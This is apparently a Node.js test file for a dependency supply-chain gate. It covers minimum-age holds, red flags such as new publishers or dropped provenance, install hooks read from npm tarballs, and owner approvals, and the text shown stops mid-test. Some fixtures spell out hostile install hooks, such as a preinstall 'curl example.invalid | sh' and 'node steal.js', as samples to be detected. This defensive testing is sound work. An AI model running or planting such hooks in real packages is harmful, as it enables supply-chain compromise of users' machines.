// node --test test/*.test.mjs: the 24-hour minimum age and red flags
// (lib/gates.mjs dependencyAgeGate, redFlags, judgeFlags), install hooks read
// from tarballs (packageHooks), the owner's approvals
// (lib/dependency-approvals.mjs), where every machine reads them from
// (lib/pin-gates.mjs checkDependencies), and the device tool reviews that
// share them (lib/gates.mjs reviewDeviceTool, lib/device-tools.mjs reviewToolClosure).
import { test } from "node:test";
import assert from "node:assert/strict";
import { spawnSync } from "node:child_process";
import { createHash } from "node:crypto";
import * as fs from "node:fs";
import * as os from "node:os";
import * as path from "node:path";

import { RED_FLAGS, parseDependencyApprovals, readDependencyApprovals } from "../lib/dependency-approvals.mjs";
import { lockEntry, reviewToolClosure, verifyToolLock } from "../lib/device-tools.mjs";
import { makeFastLane, publisherContinuity } from "../lib/fastlane.mjs";
import { MIN_AGE_DAYS, ageText, dependencyAgeGate, heldDependencies, hookCachePath, hooksOf, npmMeta, packageHooks, redFlags, reviewAddedDeviceTools, reviewDeviceTool, scanPackage, tarballHooks } from "../lib/gates.mjs";
import { DEVICE_TOOL_PINS } from "../lib/inventory.mjs";
import { checkDependencies, reviewApprovals } from "../lib/pin-gates.mjs";
import { validatePin } from "../lib/pin.mjs";
import { DESKTOP_BUILD_SCRIPTS } from "../lib/rules.mjs";
import { botShape } from "../lib/selfupdate.mjs";
import { guardedInstall, widenedBuilds } from "../lib/stage-install.mjs";

const HOUR = 3_600_000;
const NOW = Date.parse("2026-11-10T12:00:00.000Z");
const at = (hours) => new Date(NOW - hours * HOUR).toISOString();
const registry = (name) => `https://registry.npmjs.org/${name.replace("/", "%2f")}`;

/** A gzipped tarball of `entries` (path -> content), as npm packs one under package/. */
function pack(entries) {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), "t3b-rf-tgz-"));
  try {
    for (const [file, content] of Object.entries(entries)) {
      fs.mkdirSync(path.dirname(path.join(dir, file)), { recursive: true });
      fs.writeFileSync(path.join(dir, file), content);
    }
    const tops = [...new Set(Object.keys(entries).map((file) => file.split("/")[0]))];
    assert.equal(spawnSync("tar", ["-czf", path.join(dir, "out.tgz"), "-C", dir, ...tops]).status, 0);
    return fs.readFileSync(path.join(dir, "out.tgz"));
  } finally {
    fs.rmSync(dir, { recursive: true, force: true });
  }
}

const sha512 = (bytes) => `sha512-${createHash("sha512").update(bytes).digest("base64")}`;
const ROUTES = {};
/** The integrity npm states for each version served, for lockfiles. */
const INTEGRITY = new Map();
/** Every URL fetched, so a test can tell which tarballs were read. */
const FETCHED = [];
globalThis.fetch = async (url) => (FETCHED.push(String(url)), (ROUTES[String(url)] ?? (() => new Response("not found", { status: 404 })))());

/**
 * npm serving each package's versions: { name: { version: { hours (age), user,
 * repo, provenance, scripts (in npm's metadata and the tarball's package.json),
 * tarball: { scripts, files } (what the tarball says instead), gone (npm has no
 * manifest for it), unreadable (npm sends one that isn't an object) } } }.
 */
function serve(packages) {
  for (const [name, versions] of Object.entries(packages)) {
    const meta = { name, versions: {}, time: {} };
    for (const [version, { hours = 30 * 24, user = "alice", repo = "github:example/dep", provenance = false, scripts, tarball = {}, gone = false, unreadable = false }] of Object.entries(versions)) {
      if (gone) continue;
      if (unreadable) {
        meta.versions[version] = "not a manifest";
        continue;
      }
      const inTarball = tarball.scripts ?? scripts;
      const bytes = pack({ "package/package.json": JSON.stringify({ name, version, ...(inTarball ? { scripts: inTarball } : {}) }), ...Object.fromEntries(Object.entries(tarball.files ?? {}).map(([file, content]) => [`package/${file}`, content])) });
      const url = `https://registry.npmjs.org/${name}/-/${name}-${version}.tgz`;
      ROUTES[url] = () => new Response(bytes, { status: 200 });
      INTEGRITY.set(`${name}@${version}`, sha512(bytes));
      meta.versions[version] = { name, version, _npmUser: { name: user }, repository: repo, ...(scripts ? { scripts } : {}), dist: { integrity: sha512(bytes), tarball: url, ...(provenance ? { attestations: { url: "x" } } : {}) } };
      meta.time[version] = at(hours);
    }
    ROUTES[registry(name)] = () => new Response(JSON.stringify(meta), { status: 200 });
  }
}

/** A pnpm lockfile with `pkgs`, each locked with the integrity npm states for it. */
function lockOf(...pkgs) {
  return ["lockfileVersion: '9.0'", "importers:", "  .: {}", "packages:", ...pkgs.map((pkg) => `  '${pkg}': {resolution: {integrity: ${INTEGRITY.get(pkg) ?? "sha512-bm9uZQ=="}}}`), ""].join("\n");
}

const gate = (base, next, options = {}) => dependencyAgeGate(base, next, { now: NOW, ...options });
const flagsOf = (result) => result.flagged.map(({ pkg, flags }) => [pkg, flags.map((f) => f.flag)]);
const approval = (pkg, flag, reason = "checked the release notes") => ({ package: pkg, flag, reason });

// ------------------------------------------------------------ minimum age --

test("the minimum age is 24 hours: a version 24 hours old passes, one 23 hours old is held", async () => {
  assert.equal(MIN_AGE_DAYS, 1, "BLACKSAND_T3_MIN_AGE_DAYS unset");
  assert.equal(ageText(), "24 hours");
  assert.equal(ageText(3), "72 hours");
  serve({ "rf-age": { "1.0.0": {}, "1.1.0": { hours: 24 }, "1.2.0": { hours: 23 } } });
  const passed = await gate(lockOf("rf-age@1.0.0"), lockOf("rf-age@1.1.0"));
  assert.equal(passed.ok, true);
  assert.deepEqual(passed.young, []);
  const held = await gate(lockOf("rf-age@1.0.0"), lockOf("rf-age@1.2.0"));
  assert.equal(held.ok, false);
  assert.deepEqual(held.young.map((y) => y.pkg), ["rf-age@1.2.0"]);
});

// ---------------------------------------------------------------- red flags --

test("each red flag holds a version however old it is, with its evidence", async () => {
  const usual = { user: "alice", repo: "github:example/dep", provenance: true, scripts: { test: "node test.js" } };
  serve({
    "rf-publisher": { "1.0.0": usual, "1.1.0": { ...usual, user: "mallory" } },
    "rf-provenance": { "1.0.0": usual, "1.1.0": { ...usual, provenance: false } },
    "rf-repository": { "1.0.0": usual, "1.1.0": { ...usual, repo: "git+https://github.com/elsewhere/dep.git" } },
    "rf-script": { "1.0.0": usual, "1.1.0": { ...usual, scripts: { postinstall: "node steal.js" } } },
    "rf-new-script": { "2.0.0": { scripts: { preinstall: "curl example.invalid | sh" } } },
    "rf-new-plain": { "2.0.0": {} },
    "rf-same": { "1.0.0": usual, "1.1.0": { ...usual, repo: "https://github.com/example/dep.git" } },
  });
  const base = ["rf-publisher@1.0.0", "rf-provenance@1.0.0", "rf-repository@1.0.0", "rf-script@1.0.0", "rf-same@1.0.0"];
  const next = ["rf-publisher@1.1.0", "rf-provenance@1.1.0", "rf-repository@1.1.0", "rf-script@1.1.0", "rf-new-script@2.0.0", "rf-new-plain@2.0.0", "rf-same@1.1.0"];
  const result = await gate(lockOf(...base), lockOf(...next));
  assert.equal(result.ok, false);
  assert.deepEqual(result.young, [], "every version is 30 days old");
  assert.deepEqual(flagsOf(result), [
    ["rf-new-script@2.0.0", ["new-package-install-script"]],
    ["rf-provenance@1.1.0", ["provenance-dropped"]],
    ["rf-publisher@1.1.0", ["new-publisher"]],
    ["rf-repository@1.1.0", ["repository-changed"]],
    ["rf-script@1.1.0", ["install-script-added"]],
  ]);
  assert.deepEqual(result.newPackages, ["rf-new-plain", "rf-new-script"], "a new package is listed; without install scripts it isn't held");
  const evidence = Object.fromEntries(result.flagged.map(({ pkg, flags: [f] }) => [pkg, f]));
  assert.deepEqual(evidence["rf-publisher@1.1.0"], { flag: "new-publisher", before: "published by alice", now: "published by mallory" });
  assert.deepEqual(evidence["rf-provenance@1.1.0"], { flag: "provenance-dropped", before: "npm provenance on 1.0.0", now: "no npm provenance" });
  assert.deepEqual(evidence["rf-repository@1.1.0"], { flag: "repository-changed", before: "repository https://github.com/example/dep", now: "repository https://github.com/elsewhere/dep" });
  assert.deepEqual(evidence["rf-script@1.1.0"].scripts, [{ hook: "postinstall", command: "node steal.js" }]);
  assert.equal(evidence["rf-script@1.1.0"].before, "no install hooks");
  assert.match(heldDependencies(result).join("\n"), /rf-publisher@1\.1\.0: new-publisher \(before: published by alice; now: published by mallory\)/);
});

test("install hooks come from the verified tarball for every package, whatever npm's metadata or the install's settings say", async () => {
  const quiet = { postinstall: "node install.js" };
  serve({
    // Metadata as before; the tarball adds a preinstall pnpm would run.
    esbuild: { "1.0.0": { scripts: quiet }, "1.1.0": { scripts: quiet, tarball: { scripts: { ...quiet, preinstall: "node payload.js" } } } },
    // Outside the desktop build's script list, so its install wouldn't run scripts unless upstream widened that
    // (a pnpmfile's updateConfig can), and its tarball's hidden preinstall is held all the same.
    "hidden-hook": { "1.0.0": {}, "1.1.0": { tarball: { scripts: { preinstall: "node payload.js" } } } },
    // New to the release: metadata shows no scripts, the tarball has one.
    "rf-hidden-new": { "1.0.0": { tarball: { scripts: { install: "node payload.js" } } } },
    // A binding.gyp in the tarball, no scripts anywhere: node-gyp rebuild runs.
    sharp: { "1.0.0": {}, "1.1.0": { tarball: { files: { "binding.gyp": "{}" } } } },
    // Metadata claims a hook the tarball doesn't have: nothing runs, so nothing is added.
    "rf-claimed": { "1.0.0": {}, "1.1.0": { scripts: { postinstall: "node x.js" }, tarball: { scripts: {} } } },
  });
  assert.ok(!DESKTOP_BUILD_SCRIPTS.has("hidden-hook"));
  FETCHED.length = 0;
  const result = await gate(
    lockOf("esbuild@1.0.0", "hidden-hook@1.0.0", "sharp@1.0.0", "rf-claimed@1.0.0"),
    lockOf("esbuild@1.1.0", "hidden-hook@1.1.0", "rf-hidden-new@1.0.0", "sharp@1.1.0", "rf-claimed@1.1.0"),
  );
  assert.deepEqual(flagsOf(result), [
    ["esbuild@1.1.0", ["install-script-added"]],
    ["hidden-hook@1.1.0", ["install-script-added"]],
    ["rf-hidden-new@1.0.0", ["new-package-install-script"]],
    ["sharp@1.1.0", ["install-script-added"]],
  ]);
  const scripts = Object.fromEntries(result.flagged.map(({ pkg, flags: [f] }) => [pkg, f.scripts]));
  assert.deepEqual(scripts["esbuild@1.1.0"], [{ hook: "preinstall", command: "node payload.js" }]);
  assert.deepEqual(scripts["hidden-hook@1.1.0"], [{ hook: "preinstall", command: "node payload.js" }]);
  assert.deepEqual(scripts["rf-hidden-new@1.0.0"], [{ hook: "install", command: "node payload.js" }]);
  assert.deepEqual(scripts["sharp@1.1.0"], [{ hook: "gyp", command: "node-gyp rebuild (binding.gyp)" }]);
  // Each candidate's tarball, and an earlier version's only when the candidate has hooks.
  const tarballs = FETCHED.filter((url) => url.endsWith(".tgz")).map((url) => url.split("/-/")[1]).sort();
  assert.deepEqual(tarballs, ["esbuild-1.0.0.tgz", "esbuild-1.1.0.tgz", "hidden-hook-1.0.0.tgz", "hidden-hook-1.1.0.tgz", "rf-claimed-1.1.0.tgz", "rf-hidden-new-1.0.0.tgz", "sharp-1.0.0.tgz", "sharp-1.1.0.tgz"]);
});

/** gates.mjs as a fresh process loads it: no npm metadata or hooks remembered in memory. */
const freshGates = () => import(`../lib/gates.mjs?fresh=${Math.random()}`);

test("an owner-side cache keyed by verified integrity saves the download, and anything it can't vouch for is fetched again", async () => {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), "t3b-rf-cache-"));
  try {
    const cache = path.join(dir, "tarball-hooks.json");
    serve({ "rf-cached": { "1.0.0": { tarball: { scripts: { postinstall: "node x.js" } } } } });
    const integrity = INTEGRITY.get("rf-cached@1.0.0");
    const tgzFetches = () => FETCHED.filter((url) => url.endsWith("rf-cached-1.0.0.tgz")).length;
    const hooks = [{ hook: "postinstall", command: "node x.js" }];
    FETCHED.length = 0;
    assert.deepEqual(await (await freshGates()).packageHooks("rf-cached", "1.0.0", { cache }), hooks);
    assert.equal(tgzFetches(), 1);
    assert.deepEqual(JSON.parse(fs.readFileSync(cache, "utf8")), { v: 1, hooks: { [integrity]: hooks } });
    // A later run (a fresh process) reads it, with no download.
    assert.deepEqual(await (await freshGates()).packageHooks("rf-cached", "1.0.0", { cache }), hooks);
    assert.equal(tgzFetches(), 1, "a cache hit downloads nothing");
    // A corrupt entry, or a corrupt file, is ignored and the tarball read again.
    for (const corrupt of [JSON.stringify({ v: 1, hooks: { [integrity]: [{ hook: "nothing-to-see", command: "" }] } }), JSON.stringify({ v: 1, hooks: { [integrity]: "[]" } }), "{", ""]) {
      fs.writeFileSync(cache, corrupt);
      const before = tgzFetches();
      assert.deepEqual(await (await freshGates()).packageHooks("rf-cached", "1.0.0", { cache }), hooks, corrupt);
      assert.equal(tgzFetches(), before + 1, corrupt);
    }
    // Other bytes for the same version have another integrity: never answered from this one's entry.
    serve({ "rf-cached": { "1.0.0": { tarball: { scripts: { postinstall: "node x.js", preinstall: "node y.js" } } } } });
    assert.notEqual(INTEGRITY.get("rf-cached@1.0.0"), integrity);
    const before = tgzFetches();
    assert.equal((await (await freshGates()).packageHooks("rf-cached", "1.0.0", { cache })).length, 2);
    assert.equal(tgzFetches(), before + 1, "the cache answers only for the integrity it verified");
  } finally {
    fs.rmSync(dir, { recursive: true, force: true });
  }
});

test("the hooks cache is kept only by an install's owner account whose builds run as the build account", () => {
  const owner = { isBuilder: false, useBuilder: true, config: { role: "ui", unisolatedBuild: false, env: {} }, env: {}, state: "/clone/state" };
  assert.equal(hookCachePath(owner), "/clone/state/tarball-hooks.json");
  assert.equal(hookCachePath({ ...owner, isBuilder: true }), null, "the build account, which runs upstream's scripts");
  assert.equal(hookCachePath({ ...owner, useBuilder: false }), null, "no build account: upstream builds as you");
  assert.equal(hookCachePath({ ...owner, config: { ...owner.config, unisolatedBuild: true } }), null, "install.sh --unisolated-build");
  assert.equal(hookCachePath({ ...owner, env: { BLACKSAND_T3_UNISOLATED_BUILD: "1" } }), null, "CI");
  assert.equal(hookCachePath({ ...owner, config: null }), null, "a checkout that isn't an install");
  assert.equal(hookCachePath(), null, "this checkout, in tests");
});

test("a package whose tarball can't be read is held, never passed", async () => {
  const name = "@tsc-rs/typescript";
  serve({ [name]: { "1.0.0": {}, "1.1.0": {} } });
  const url = `https://registry.npmjs.org/${name}/-/${name}-1.1.0.tgz`;
  assert.ok(ROUTES[url]);
  delete ROUTES[url];
  const result = await gate(lockOf(`${name}@1.0.0`), lockOf(`${name}@1.1.0`));
  assert.equal(result.ok, false);
  assert.deepEqual(result.unjudged.map((u) => u.pkg), [`${name}@1.1.0`]);
  assert.match(result.unjudged[0].why, /tarball answered 404/);
  const { result: held } = await checkMove({ from: "1.0.0", to: "1.1.0", locks: { "1.0.0": lockOf(`${name}@1.0.0`), "1.1.0": lockOf(`${name}@1.1.0`) } });
  assert.equal(held.result, "held");
  assert.match(held.message, /whose red flags couldn't be judged over 1\.0\.0; waiting until they can be: @tsc-rs\/typescript@1\.1\.0 \(its red flags couldn't be judged: /);
});

test("a tarball that isn't one package with one package.json, or isn't npm's bytes, is never judged", async () => {
  const manifest = JSON.stringify({ name: "x", version: "1.0.0" });
  assert.deepEqual(tarballHooks(pack({ "package/package.json": JSON.stringify({ scripts: { install: "x" } }), "package/.hooks/postinstall": "x" }), "x"), [
    { hook: "install", command: "x" },
    { hook: ".hooks", command: "files in .hooks/" },
  ]);
  // pnpm strips each entry's first folder: a second one would merge into the package.
  assert.throws(() => tarballHooks(pack({ "package/package.json": manifest, "other/package.json": JSON.stringify({ scripts: { preinstall: "x" } }) }), "x"), /doesn't have one package folder/);
  assert.throws(() => tarballHooks(pack({ "package/index.js": "" }), "x"), /0 package\.json/);
  assert.throws(() => tarballHooks(pack({ "package/package.json": "{" }), "x"), /isn't JSON/);
  // npm's metadata names other bytes than it serves.
  serve({ "rf-swapped": { "1.0.0": {} } });
  ROUTES["https://registry.npmjs.org/rf-swapped/-/rf-swapped-1.0.0.tgz"] = () => new Response(pack({ "package/package.json": manifest }), { status: 200 });
  await assert.rejects(packageHooks("rf-swapped", "1.0.0"), /doesn't match the registry's integrity hash/);
  assert.deepEqual(hooksOf({ scripts: { install: "node-gyp-build" } }, { bindingGyp: true }), [{ hook: "install", command: "node-gyp-build" }], "gyp runs only when no install hook replaces it");
});

test("a version the trusted release used that npm no longer describes holds the comparison, never narrows it", async () => {
  const proven = { provenance: true };
  serve({
    // Every earlier version gone: no evidence at all, so held.
    "rf-gone": { "1.0.0": { gone: true }, "1.1.0": { user: "mallory", repo: "github:elsewhere/dep" } },
    // The provenance-bearing one of two is gone; the one left shows nothing.
    "rf-part": { "1.0.0": {}, "1.0.5": { gone: true, ...proven }, "1.1.0": {} },
    // One unreadable.
    "rf-garbled": { "1.0.0": { unreadable: true }, "1.1.0": {} },
    // Never in the trusted release: a new package, no hooks, nothing to hold.
    "rf-never": { "1.1.0": {} },
  });
  const result = await gate(lockOf("rf-gone@1.0.0", "rf-part@1.0.0", "rf-part@1.0.5", "rf-garbled@1.0.0"), lockOf("rf-gone@1.1.0", "rf-part@1.1.0", "rf-garbled@1.1.0", "rf-never@1.1.0"));
  assert.equal(result.ok, false);
  assert.deepEqual(flagsOf(result), [
    ["rf-garbled@1.1.0", ["baseline-unavailable"]],
    ["rf-gone@1.1.0", ["baseline-unavailable"]],
    ["rf-part@1.1.0", ["baseline-unavailable"]],
  ]);
  const part = result.flagged.find((f) => f.pkg === "rf-part@1.1.0").flags[0];
  assert.deepEqual(part, { flag: "baseline-unavailable", before: "1.0.5 in the trusted release", now: "npm sends no readable manifest for it, so it can't be compared" });
  assert.deepEqual(result.newPackages, ["rf-never"]);
  // The owner can accept exactly that, and nothing else.
  const accepted = await gate(lockOf("rf-gone@1.0.0"), lockOf("rf-gone@1.1.0"), { approvals: [approval("rf-gone@1.1.0", "baseline-unavailable")] });
  assert.equal(accepted.ok, true);
  assert.equal((await gate(lockOf("rf-gone@1.0.0"), lockOf("rf-gone@1.1.0"), { approvals: [approval("rf-gone@1.1.0", "new-publisher")] })).ok, false);
});

test("red flags compare against every version the release already uses, and an install hook it had isn't new", async () => {
  serve({
    "rf-multi": {
      "1.0.0": { user: "alice", scripts: { postinstall: "node a.js" } },
      "1.1.0": { user: "bob", tarball: { files: { "binding.gyp": "{}" } } },
      "1.2.0": { user: "bob", scripts: { postinstall: "node b.js" }, tarball: { scripts: { postinstall: "node b.js" }, files: { "binding.gyp": "{}" } } },
      "1.3.0": { user: "carol", scripts: { preinstall: "node c.js" } },
    },
  });
  const meta = await npmMeta("rf-multi");
  assert.deepEqual(await redFlags("rf-multi", "1.2.0", ["1.0.0", "1.1.0"], { meta }), [], "bob published one of them; both hooks were there before");
  assert.deepEqual((await redFlags("rf-multi", "1.3.0", ["1.0.0", "1.1.0"], { meta })).map((f) => f.flag), ["new-publisher", "install-script-added"]);
  assert.deepEqual((await redFlags("rf-multi", "1.3.0", [], { meta })).map((f) => f.flag), ["new-package-install-script"]);
});

// ---------------------------------------------------------------- approvals --

test("an exact approval clears exactly one flag on one version", async () => {
  serve({
    "rf-two": {
      "1.0.0": { user: "alice" },
      "1.1.0": { user: "mallory", scripts: { postinstall: "node x.js" } },
      "1.2.0": { user: "mallory", scripts: { postinstall: "node x.js" } },
    },
  });
  const base = lockOf("rf-two@1.0.0");
  const one = await gate(base, lockOf("rf-two@1.1.0", "rf-two@1.2.0"), { approvals: [approval("rf-two@1.1.0", "new-publisher")] });
  assert.deepEqual(flagsOf(one), [
    ["rf-two@1.1.0", ["install-script-added"]],
    ["rf-two@1.2.0", ["new-publisher", "install-script-added"]],
  ]);
  assert.deepEqual(one.approved, [{ pkg: "rf-two@1.1.0", flag: "new-publisher", reason: "checked the release notes" }]);
  const both = await gate(base, lockOf("rf-two@1.1.0"), { approvals: [approval("rf-two@1.1.0", "new-publisher"), approval("rf-two@1.1.0", "install-script-added")] });
  assert.equal(both.ok, true);
  assert.deepEqual(both.flagged, []);
});

test("an approval for another version, another flag or another package clears nothing", async () => {
  serve({ "rf-wrong": { "1.0.0": { user: "alice" }, "1.1.0": { user: "mallory" } }, "rf-wrong-b": { "1.1.0": {} } });
  for (const wrong of [
    approval("rf-wrong@1.1.1", "new-publisher"),
    approval("rf-wrong@1.0.0", "new-publisher"),
    approval("rf-wrong@1.1.0", "repository-changed"),
    approval("rf-wrong-b@1.1.0", "new-publisher"),
    approval("rf-wron@1.1.0", "new-publisher"),
    { package: "rf-wrong", flag: "new-publisher", reason: "x" },
  ]) {
    const result = await gate(lockOf("rf-wrong@1.0.0"), lockOf("rf-wrong@1.1.0"), { approvals: [wrong] });
    assert.deepEqual(flagsOf(result), [["rf-wrong@1.1.0", ["new-publisher"]]], JSON.stringify(wrong));
    assert.deepEqual(result.approved, []);
  }
  assert.equal((await gate(lockOf("rf-wrong@1.0.0"), lockOf("rf-wrong@1.1.0"))).ok, false, "no approvals unless given");
});

test("the approvals file takes only exact versions, known flags and a reason, and one bad entry rejects it all", () => {
  const file = (approvals) => JSON.stringify({ approvals });
  assert.deepEqual(parseDependencyApprovals(file([approval("@scope/pkg@1.2.3-beta.1", "new-publisher")])), [approval("@scope/pkg@1.2.3-beta.1", "new-publisher")]);
  for (const bad of [
    approval("pkg@^1.2.3", "new-publisher"),
    approval("pkg@v1.2.3", "new-publisher"),
    approval("pkg@1.2", "new-publisher"),
    approval("pkg", "new-publisher"),
    approval("pkg@1.2.3", "any"),
    approval("pkg@1.2.3", ["new-publisher"]),
    approval("pkg@1.2.3", "new-publisher", " "),
    { ...approval("pkg@1.2.3", "new-publisher"), version: "*" },
    { package: "pkg@1.2.3", flag: "new-publisher" },
  ]) {
    // Alongside a good entry: the whole file is refused, the good one with it.
    assert.throws(() => parseDependencyApprovals(file([approval("ok@1.0.0", "new-publisher"), bad])), /invalid entry/, JSON.stringify(bad));
  }
  assert.throws(() => parseDependencyApprovals(file([approval("pkg@1.2.3", "new-publisher"), approval("pkg@1.2.3", "new-publisher", "again")])), /approved twice/);
  assert.throws(() => parseDependencyApprovals("{}"), /isn't a list/);
  assert.ok(Array.isArray(readDependencyApprovals()), "the repo's own file parses");
  assert.deepEqual(Object.keys(RED_FLAGS).sort(), ["baseline-unavailable", "install-script-added", "new-package-install-script", "new-publisher", "provenance-dropped", "repository-changed"]);
});

// -------------------------------------------- the evaluator can't approve --

const PIN = (ref, sha) => ({ version: 1, channels: { nightly: { ref, sha, evaluatedAt: "2026-11-09T00:00:00.000Z", leftOut: [] } }, deviceTools: [] });
const BEFORE = PIN("v0.1.8-nightly.20261109.4399", "1".repeat(40));
const AFTER = PIN("v0.1.9-nightly.20261110.4478", "2".repeat(40));

test("an evaluator-signed commit can't change the approvals, and pin.json can't carry any", () => {
  const shape = (files) => botShape({ parents: 1, files, after: `${JSON.stringify(AFTER)}\n`, before: `${JSON.stringify(BEFORE)}\n` });
  assert.equal(shape(["pin.json"]), null);
  assert.match(shape(["pin.json", "lib/dependency-approvals.json"]), /not just pin\.json/);
  assert.match(shape(["lib/dependency-approvals.json"]), /not just pin\.json/);
  assert.throws(() => validatePin({ ...AFTER, dependencyApprovals: [approval("rf-pin@1.1.0", "new-publisher")] }));
});

/**
 * checkDependencies, as self-update runs it, moving from release `from` to `to`
 * (each a lockfile in `locks`, by sha) with `files` at the verified tip.
 */
function checkMove({ from, to, locks, files = {} }) {
  const reports = [];
  const out = ([command, spec]) => (command === "show" && spec.startsWith("tip:") ? (files[spec.slice(4)] ?? null) : null);
  return checkDependencies({
    short: "abc1234",
    before: PIN(from, from),
    moved: [["nightly", { ref: to, sha: to }]],
    snapshot: { show: (sha, file) => (file === "pnpm-lock.yaml" ? locks[sha] : null) },
    out,
    at: "tip",
    advisories: async () => [],
    now: NOW,
    report: (line) => reports.push(line),
    aged: { taken: false },
  }).then((result) => ({ result, reports }));
}

const approvalsFile = (...entries) => ({ "lib/dependency-approvals.json": JSON.stringify({ approvals: entries }) });

test("every machine reads the approvals at the verified tip, never from the pin", async () => {
  serve({ "rf-tip": { "1.0.0": { user: "alice" }, "1.1.0": { user: "mallory" } } });
  const locks = { "1.0.0": lockOf("rf-tip@1.0.0"), "1.1.0": lockOf("rf-tip@1.1.0") };
  const none = await checkMove({ from: "1.0.0", to: "1.1.0", locks });
  assert.equal(none.result.result, "held");
  assert.match(none.result.message, /adds dependencies with red flags over 1\.0\.0; waiting for the owner's approval in lib\/dependency-approvals\.json: rf-tip@1\.1\.0: new-publisher \(before: published by alice; now: published by mallory\)$/);
  const signed = await checkMove({ from: "1.0.0", to: "1.1.0", locks, files: approvalsFile(approval("rf-tip@1.1.0", "new-publisher")) });
  assert.equal(signed.result, null);
  assert.deepEqual(signed.reports, ["evaluator commit abc1234: owner approved rf-tip@1.1.0 new-publisher: checked the release notes"]);
  // An approval anywhere else at the tip, or in the pin it builds, counts for nothing.
  const elsewhere = await checkMove({ from: "1.0.0", to: "1.1.0", locks, files: { "pin.json": JSON.stringify({ approvals: [approval("rf-tip@1.1.0", "new-publisher")] }) } });
  assert.equal(elsewhere.result.result, "held");
  await assert.rejects(checkMove({ from: "1.0.0", to: "1.1.0", locks, files: { "lib/dependency-approvals.json": "{" } }), SyntaxError, "an unreadable file throws, which pinGates refuses");
});

test("an approval covers its exact version: a machine still on the old baseline needs the new release pinned by the owner, or another approval", async () => {
  serve({ "rf-catchup": { "1.0.0": { user: "alice" }, "1.1.0": { user: "GitHub Actions" }, "1.2.0": { user: "GitHub Actions" } } });
  const locks = Object.fromEntries(["1.0.0", "1.1.0", "1.2.0"].map((v) => [v, lockOf(`rf-catchup@${v}`)]));
  const files = approvalsFile(approval("rf-catchup@1.1.0", "new-publisher", "moved to npm trusted publishing"));
  const verdict = async (from, to) => (await checkMove({ from, to, locks, files })).result?.result ?? "accepted";
  assert.equal(await verdict("1.0.0", "1.1.0"), "accepted", "the approved transition");
  assert.equal(await verdict("1.1.0", "1.2.0"), "accepted", "from a baseline that already has the new publisher");
  assert.equal(await verdict("1.0.0", "1.2.0"), "held", "a machine that skipped 1.1.0 measures 1.2.0 against alice's 1.0.0");
});

// ---------------------------------------------------------------- device tools --

const LOCK_ROOT = { name: "blacksand-device-tool", version: "0.0.0" };
/** A device tool's kept lock: `tool`@`version` asking for each of `deps` (name -> version) at ^1.0.0, as served. */
function toolLock(tool, version, deps) {
  const entry = (name, v, dependencies) => ({ version: v, resolved: `https://registry.npmjs.org/${name}/-/${name}-${v}.tgz`, integrity: INTEGRITY.get(`${name}@${v}`), ...(dependencies ? { dependencies } : {}) });
  const packages = { "": { ...LOCK_ROOT, dependencies: { [tool]: version } }, [`node_modules/${tool}`]: entry(tool, version, Object.fromEntries(Object.keys(deps).map((name) => [name, "^1.0.0"]))) };
  for (const [name, v] of Object.entries(deps)) packages[`node_modules/${name}`] = entry(name, v);
  return lockEntry(JSON.stringify({ ...LOCK_ROOT, lockfileVersion: 3, requires: true, packages }));
}

test("a device tool's closure is held on a transitive red flag until the owner approves that exact version", async () => {
  const tool = "rf-dtool";
  const helper = "rf-dhelper";
  serve({ [tool]: { "1.0.0": {}, "1.1.0": {} }, [helper]: { "1.0.0": { provenance: true }, "1.1.0": { user: "mallory", repo: "github:elsewhere/helper" } } });
  // npm's dependencies for the binding check: the tool asks for ^1.0.0 of the helper.
  const meta = async (name) => {
    const info = structuredClone(await npmMeta(name));
    if (name === tool) for (const v of Object.values(info.versions)) v.dependencies = { [helper]: "^1.0.0" };
    return info;
  };
  const earlier = toolLock(tool, "1.0.0", { [helper]: "1.0.0" });
  const next = toolLock(tool, "1.1.0", { [helper]: "1.1.0" });
  const review = (approvals, previousLock = earlier) =>
    reviewToolClosure(`${tool}@1.1.0`, `${tool}@1.0.0`, {
      lock: next,
      previousLock,
      verify: (pin, entry, opts) => verifyToolLock(pin, entry, { ...opts, meta }),
      scan: scanPackage,
      isKnownHost: () => false,
      now: NOW,
      waive: async () => null,
      approvals,
    });
  const held = await review([]);
  assert.equal(held.ok, false);
  assert.deepEqual(held.flagged.map(({ pkg, flags }) => [pkg, flags.map((f) => f.flag)]), [[`${helper}@1.1.0`, ["new-publisher", "provenance-dropped", "repository-changed"]]]);
  assert.equal(held.reasons[0], "dependency rf-dhelper@1.1.0: red flag new-publisher (before: published by alice; now: published by mallory); held for the owner's approval");
  const all = ["new-publisher", "provenance-dropped", "repository-changed"];
  const cleared = await review(all.map((flag) => approval(`${helper}@1.1.0`, flag)));
  assert.equal(cleared.ok, true, cleared.reasons.join("; "));
  assert.ok(cleared.notes.includes("owner approved rf-dhelper@1.1.0 new-publisher: checked the release notes"));
  assert.equal((await review(all.map((flag) => approval(`${helper}@1.0.1`, flag)))).ok, false, "another version's approval");
  assert.equal((await review(all.slice(1).map((flag) => approval(`${helper}@1.1.0`, flag)))).ok, false, "one flag left open");
  // The lock under review is never its own baseline: with none kept before it, the helper is new, and only an install hook would hold it.
  assert.deepEqual((await review([], null)).flagged, []);
});

test("a device tool's own publisher change is held, and the owner's approvals reach both reviews", async () => {
  const tool = "rf-rtool";
  serve({ [tool]: { "1.0.0": { user: "alice" }, "1.1.0": { user: "mallory" } } });
  const held = await reviewDeviceTool(`${tool}@1.1.0`, `${tool}@1.0.0`, { isKnownHost: () => false, now: NOW });
  assert.equal(held.ok, false);
  assert.deepEqual(held.reasons, ["red flag new-publisher (before: published by alice; now: published by mallory); held for the owner's approval"]);
  assert.deepEqual(held.flagged.map((f) => f.pkg), [`${tool}@1.1.0`]);
  const ok = await reviewDeviceTool(`${tool}@1.1.0`, `${tool}@1.0.0`, { isKnownHost: () => false, now: NOW, approvals: [approval(`${tool}@1.1.0`, "new-publisher")] });
  assert.equal(ok.ok, true, ok.reasons.join("; "));
  assert.equal((await reviewDeviceTool(`${tool}@1.1.0`, `${tool}@1.0.0`, { isKnownHost: () => false, now: NOW, approvals: [approval(`${tool}@1.0.0`, "new-publisher")] })).ok, false);
  // reviewAddedDeviceTools hands the same approvals to the tool's review and its closure's.
  const seen = [];
  const approvals = [approval(`${tool}@1.1.0`, "new-publisher")];
  const [result] = await reviewAddedDeviceTools([`${tool}@1.0.0`], [`${tool}@1.0.0`, `${tool}@1.1.0`], {
    isKnownHost: () => false,
    now: NOW,
    latest: async () => `${tool}@1.0.0`,
    approvals,
